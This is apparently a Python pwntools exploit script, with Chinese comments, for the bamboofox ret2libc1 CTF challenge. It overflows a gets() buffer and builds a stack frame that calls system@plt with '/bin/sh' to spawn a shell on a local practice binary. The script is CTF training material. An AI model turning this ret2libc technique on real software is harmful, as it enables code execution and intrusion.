#!/usr/bin/env python3
"""
ret2libc1 —— 程序自带 system@PLT 和 "/bin/sh"，手动构造 system 的栈帧

程序：bamboofox ret2libc1（CTF-Wiki，i386，动态链接）
保护：Partial RELRO / No canary / NX enabled / No PIE
漏洞：gets(buf1) 栈溢出

i386 cdecl：函数参数通过栈传递。返回地址被覆盖为 system@plt 后，
栈布局必须为：
    [system@plt] [system 的返回地址] [system 的参数 &"/bin/sh"]
system 并不知道自己是被 ret 进来的，它按正常 cdecl 约定读取 [esp+4]。
"""

from common import *

OFFSET = 112


def main():
    args = build_parser("ret2libc1 exploit").parse_args()
    init()

    elf = ELF(bin_path("ret2libc1"))
    system_plt = elf.plt["system"]
    bin_sh = next(elf.search(b"/bin/sh"))
    log.info("system@plt = %#x", system_plt)
    log.info("/bin/sh    = %#x", bin_sh)
    check(elf.read(bin_sh, 8) == b"/bin/sh\x00", "/bin/sh 字符串存在")

    payload = flat(
        b"A" * OFFSET,
        p32(system_plt),
        p32(0xDEADBEEF),   # system 的返回地址，shell 退出后进程会崩溃，不影响
        p32(bin_sh),
    )
    log.info("栈帧: [system@plt][fake_ret][&/bin/sh]")

    p = process(bin_path("ret2libc1"))
    p.recvuntil(b">_<")
    p.sendline(payload)
    return finish(p, args)


if __name__ == "__main__":
    raise SystemExit(0 if main() else 1)
